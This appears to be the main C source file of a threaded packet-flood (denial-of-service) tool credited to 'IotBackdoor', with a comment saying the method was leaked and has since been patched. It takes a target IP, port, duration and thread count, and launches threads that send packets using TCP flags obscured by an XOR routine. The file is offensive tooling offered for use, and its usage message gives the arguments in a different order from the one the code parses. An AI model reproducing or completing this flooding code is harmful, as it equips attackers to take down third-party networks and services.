#include "common.h"
#include "attack.h"
#include "utils.h"

//
// SADLY THIS METHOD IS PATCHED ! 
//
// Im the original author of this method it was leaked before
//

int main(int argc, char *argv[]) {
    /**
     * @param argc: (int) The number of command-line arguments.
     * @param argv: (char *[]) An array of command-line arguments.
    */
    srand(time(0));
    fprintf(
        stdout,
        " _ __              __   _  _\n"
        "' )  )        /   /  ) // //\n"
        " /--'. . _   /_  /--/ // // \n"
        "/   (_/_/_)_/ /_/  (_</_</_ \n"
        "Written By: IotBackdoor\n"
    );
    if (argc != 6) {
        fprintf(stderr, "Usage: %s ip port seconds threads limiter\n", argv[0]);
        return 1;
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int seconds = atoi(argv[3]);
    int limiter = atoi(argv[4]);
    int threads = atoi(argv[5]);

    if (limiter < 0) {
        fprintf(stderr, "Limiter must be 0 or above\n");
        return 1;
    }
    pthread_t thread_id[threads];

    char *flags = "\x10\x03\x11";

    for (int i = 0; i < threads; i++) {
        struct thread_args *args = malloc(sizeof(struct thread_args));
        if (args == NULL) {
            fprintf(stderr, "Failed to allocate memory for thread arguments\n");
            continue;
        }
        strcpy(args->dest_ip, ip);
        args->dest_port = port;
        args->seconds = seconds;
        args->limiter = limiter;
        strcpy(args->flags, decrypt_and_reverse(flags, 0x42));

        if (pthread_create(&thread_id[i], NULL, send_packets, (void *)args) != 0) {
            fprintf(stderr, "Error creating thread\n");
            free(args);
            continue;
        }
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(thread_id[i], NULL);
    }

    return 0;
}
